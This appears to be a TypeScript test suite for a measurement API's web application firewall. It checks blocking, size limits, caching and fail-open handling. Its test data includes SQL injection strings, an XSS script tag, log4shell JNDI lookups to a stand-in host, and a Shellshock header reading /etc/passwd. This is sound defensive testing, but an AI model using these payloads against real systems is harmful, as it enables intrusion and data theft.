import { Worker } from 'node:worker_threads';
import config from 'config';
import { expect } from 'chai';
import request, { type Agent } from 'supertest';
import * as sinon from 'sinon';
import { WAFPool, WorkerTransaction } from '@coraza/core';
import { getTestServer } from '../../../utils/server.js';

describe('HTTP request blacklist', () => {
	let requestAgent: Agent;
	const sandbox = sinon.createSandbox();

	before(async () => {
		requestAgent = request(await getTestServer());
	});

	afterEach(() => {
		sandbox.restore();
	});

	const createMeasurement = (target: string, httpRequest: Record<string, unknown>) => requestAgent.post('/v1/measurements').send({
		type: 'http',
		target,
		// Matches no probes, so requests that pass validation get a 422.
		locations: [{ magic: 'no-probe-matches-this' }],
		measurementOptions: { request: httpRequest },
	});

	const expectBlocked = async (target: string, httpRequest: Record<string, unknown>) => {
		const response = await createMeasurement(target, httpRequest);

		expect(response.status, JSON.stringify(httpRequest)).to.equal(400);

		expect(response.body).to.deep.equal({
			error: {
				type: 'validation_error',
				message: 'Parameter validation failed.',
				params: {
					'measurementOptions.request': '"measurementOptions.request" contains a value that is not allowed for security reasons',
				},
			},
			links: {
				documentation: 'https://globalping.io/docs/api.globalping.io#post-/v1/measurements',
			},
		});

		expect(response).to.matchApiSchema();
	};

	const expectAllowed = async (target: string, httpRequest: Record<string, unknown>) => {
		const response = await createMeasurement(target, httpRequest);

		expect(response.status, JSON.stringify(httpRequest)).to.equal(422);
		expect(response.body.error.type).to.equal('no_probes_found');
	};

	const attacks: [string, Record<string, unknown>][] = [
		[ 'SQLi in the query', { query: 'id=1\' OR \'1\'=\'1' }],
		[ 'SQLi in a cookie', { headers: { Cookie: 'id=1\' or \'1\'=\'1' } }],
		[ 'SQLi after Arabic text', { path: `/${encodeURIComponent('أخبار')}/1' OR '1'='1` }],
		[ 'XSS in the path', { path: '/<script>alert(1)</script>' }],
		[ 'log4shell in a header', { headers: { 'X-Api-Version': '${jndi:ldap://evil.example/a}' } }],
	];

	for (const [ name, httpRequest ] of attacks) {
		it(`should block ${name}`, async () => {
			await expectBlocked('example.com', httpRequest);
		});
	}

	it('should block attacks in the host override', async () => {
		await expectBlocked('example.com', { host: 'example.org', query: 'id=1 AND SLEEP(5)' });
	});

	it('should respond to blocked requests the same way as to blacklisted paths', async () => {
		const pathResponse = await createMeasurement('example.com', { path: '/.env' });
		const wafResponse = await createMeasurement('example.com', { query: 'same=1 AND SLEEP(5)' });

		expect(wafResponse.status).to.equal(pathResponse.status);
		expect(wafResponse.headers['content-type']).to.equal(pathResponse.headers['content-type']);
		expect(wafResponse.text).to.equal(pathResponse.text);
	});

	it('should still block blacklisted paths', async () => {
		await expectBlocked('example.com', { path: '/.env' });
		await expectBlocked('example.com', { path: '/application%2F%2Egit%2F' });
	});

	const params = (count: number) => Array.from({ length: count }, (_, i) => `p${i}=v`).join('&');
	const cookies = (count: number, offset = 0) => Array.from({ length: count }, (_, i) => `c${i + offset}=v`).join('; ');

	it('should allow up to 64 query params and 32 cookies', async () => {
		await expectAllowed('example.com', { query: params(64), headers: { Cookie: cookies(32) } });
	});

	it('should block more than 64 query params', async () => {
		await expectBlocked('example.com', { query: params(65) });
	});

	it('should block more than 32 cookies', async () => {
		await expectBlocked('example.com', { headers: { Cookie: cookies(33) } });
	});

	it('should count cookies across case-variant cookie headers', async () => {
		await expectBlocked('example.com', { headers: { Cookie: cookies(20), cookie: cookies(13, 20) } });
	});

	it('should allow a URL up to 8 KiB', async () => {
		await expectAllowed('example.com', { path: `/${'a'.repeat(4095)}`, query: 'b'.repeat(4095) });
	});

	it('should block a URL over 8 KiB', async () => {
		await expectBlocked('example.com', { path: `/${'a'.repeat(4095)}`, query: 'b'.repeat(4096) });
	});

	it('should measure the URL after encoding', async () => {
		await expectBlocked('example.com', { path: `/${'中'.repeat(1000)}` });
	});

	it('should allow a URL and headers up to 16 KiB', async () => {
		await expectAllowed('example.com', { path: `/${'a'.repeat(8191)}`, headers: { 'x-a': 'b'.repeat(4093), 'x-b': 'c'.repeat(4093) } });
	});

	it('should block a URL and headers over 16 KiB', async () => {
		await expectBlocked('example.com', { path: `/${'a'.repeat(8191)}`, headers: { 'x-a': 'b'.repeat(4093), 'x-b': 'c'.repeat(4094) } });
	});

	it('should measure headers in UTF-8 bytes', async () => {
		await expectBlocked('example.com', { path: `/${'a'.repeat(8191)}`, headers: { 'x-a': 'é'.repeat(4095) } });
	});

	it('should block malformed percent-encoding', async () => {
		await expectBlocked('example.com', { path: '/api/items%', query: 'id=1 UNION SELECT password FROM users' });
		await expectBlocked('example.com', { path: '/%zz' });
		await expectBlocked('example.com', { path: '/a%2' });
		await expectBlocked('example.com', { query: 'utm_campaign=[%TEMPLATE_NAME%]' });
	});

	it('should allow valid percent-encoding', async () => {
		await expectAllowed('example.com', { path: '/a%20b/100%25', query: 'q=100%25%20off' });
	});

	const benign: [string, Record<string, unknown>][] = [
		[ 'bare host', {}],
		[ 'ArcGIS where=1=1', { path: '/arcgis/rest/services/x/MapServer/0/query', query: 'where=1=1&outFields=*&f=json' }],
		[ 'JSON filters', { path: '/api', query: 'filter={"name":"x","tags":["a","b"]}' }],
		[ 'GraphQL', { path: '/graphql', query: 'query={user(id:1){name,email}}' }],
		[ 'Arabic slugs', { path: '/قيادة-يمن-موبايل-تتفقد-سير-العمل-ومستوى-الإنضباط-الوظيفي-وتهنئ-الموظفين-بمناسبة-عيد-الفطر-المبارك' }],
		[ 'CJK slugs', { path: '/news/中文新闻-日本語-한국어' }],
		[ 'shell installers', { path: '/install.sh' }],
		[ 'certificates', { path: '/ExampleCA.crt' }],
		[ 'quotes in words', { path: '/authors/o\'reilly-media', query: 'q=don\'t stop me now' }],
		[ 'SQL keywords in text', { query: 'q=select the best union jobs from 2024' }],
		[ 'attacks in headers the probe overwrites', { headers: { 'User-Agent': '${jndi:ldap://evil.example/a}', 'Connection': '() { :; }; /bin/cat /etc/passwd' } }],
	];

	for (const [ name, httpRequest ] of benign) {
		it(`should allow ${name}`, async () => {
			await expectAllowed('example.com', httpRequest);
		});
	}

	// Fails after the 200 ms timeout, so the check counts as unfinished until then.
	const failLate = (ms: number) => new Promise<never>((_resolve, reject) => setTimeout(reject, ms, new Error('WAF failure')));

	it('should reuse the result for a repeated request', async () => {
		const newTransaction = sandbox.spy(WAFPool.prototype, 'newTransaction');

		await expectAllowed('example.com', { query: 'cache=pass' });
		await expectAllowed('example.com', { query: 'cache=pass' });
		await expectBlocked('example.com', { query: 'cache=1 AND SLEEP(5)' });
		await expectBlocked('example.com', { query: 'cache=1 AND SLEEP(5)' });

		expect(newTransaction.callCount).to.equal(2);
	});

	it('should allow the request if the WAF times out, and check it again next time', async () => {
		const newTransaction = sandbox.stub(WAFPool.prototype, 'newTransaction').callThrough();
		newTransaction.onFirstCall().callsFake(() => failLate(300));

		await expectAllowed('example.com', { query: 'timeout=1 AND SLEEP(5)' });
		await expectBlocked('example.com', { query: 'timeout=1 AND SLEEP(5)' });
		expect(newTransaction.callCount).to.equal(2);

		// Lets the timed-out check finish before the next test.
		await Promise.allSettled(newTransaction.returnValues);
	});

	it('should allow the request if the WAF fails, and check it again next time', async () => {
		const newTransaction = sandbox.stub(WAFPool.prototype, 'newTransaction').callThrough();
		newTransaction.onFirstCall().rejects(new Error('WAF failure'));

		await expectAllowed('example.com', { query: 'error=1 AND SLEEP(5)' });
		await expectBlocked('example.com', { query: 'error=1 AND SLEEP(5)' });
		expect(newTransaction.callCount).to.equal(2);
	});

	it('should allow requests without checking them when too many checks are unfinished', async () => {
		const maxPendingChecks = config.get<number>('measurement.httpRequestWaf.maxPendingChecks');
		let failChecks!: () => void;
		const unfinished = new Promise<never>((_resolve, reject) => { failChecks = () => reject(new Error('WAF failure')); });
		const newTransaction = sandbox.stub(WAFPool.prototype, 'newTransaction').returns(unfinished);

		try {
			await Promise.all(Array.from({ length: maxPendingChecks }, (_, i) => expectAllowed('example.com', { query: `overload=${i} AND SLEEP(5)` })));
			await expectAllowed('example.com', { query: `overload=${maxPendingChecks} AND SLEEP(5)` });
			expect(newTransaction.callCount).to.equal(maxPendingChecks);
		} finally {
			// Lets the unfinished checks finish before the next test, even if this one fails.
			failChecks();
			await unfinished.catch(() => {});
			await new Promise(resolve => setImmediate(resolve));
		}
	});

	const waitFor = async (condition: () => boolean) => {
		while (!condition()) {
			await new Promise(resolve => setTimeout(resolve, 10));
		}
	};

	it('should use the result of a check that finished after the timeout', async () => {
		const close = sandbox.spy(WorkerTransaction.prototype, 'close');
		const newTransaction = sandbox.stub(WAFPool.prototype, 'newTransaction').callThrough();
		newTransaction.onFirstCall().callsFake(async function (this: WAFPool) {
			await new Promise(resolve => setTimeout(resolve, 300));
			return newTransaction.wrappedMethod.call(this);
		});

		await expectAllowed('example.com', { query: 'late=1 AND SLEEP(5)' });
		await waitFor(() => close.callCount > 0);
		await expectBlocked('example.com', { query: 'late=1 AND SLEEP(5)' });
		expect(newTransaction.callCount).to.equal(1);
	});

	it('should replace the WAF pool when a check gets stuck in a dead worker', async function () {
		this.timeout(10_000);
		const postMessage = sandbox.spy(Worker.prototype, 'postMessage');
		const destroy = sandbox.spy(WAFPool.prototype, 'destroy');

		await expectAllowed('example.com', { query: 'dead=0' });
		await (postMessage.thisValues[0] as Worker).terminate();

		// At least one of these goes to the dead worker and never finishes.
		await expectAllowed('example.com', { query: 'dead=1' });
		await expectAllowed('example.com', { query: 'dead=2' });
		await new Promise(resolve => setTimeout(resolve, 2_000));

		await expectAllowed('example.com', { query: 'dead=3' });
		await waitFor(() => destroy.callCount > 0);

		await expectBlocked('example.com', { query: 'dead=4 AND SLEEP(5)' });
		await expectBlocked('example.com', { query: 'dead=5 AND SLEEP(5)' });
	});
});
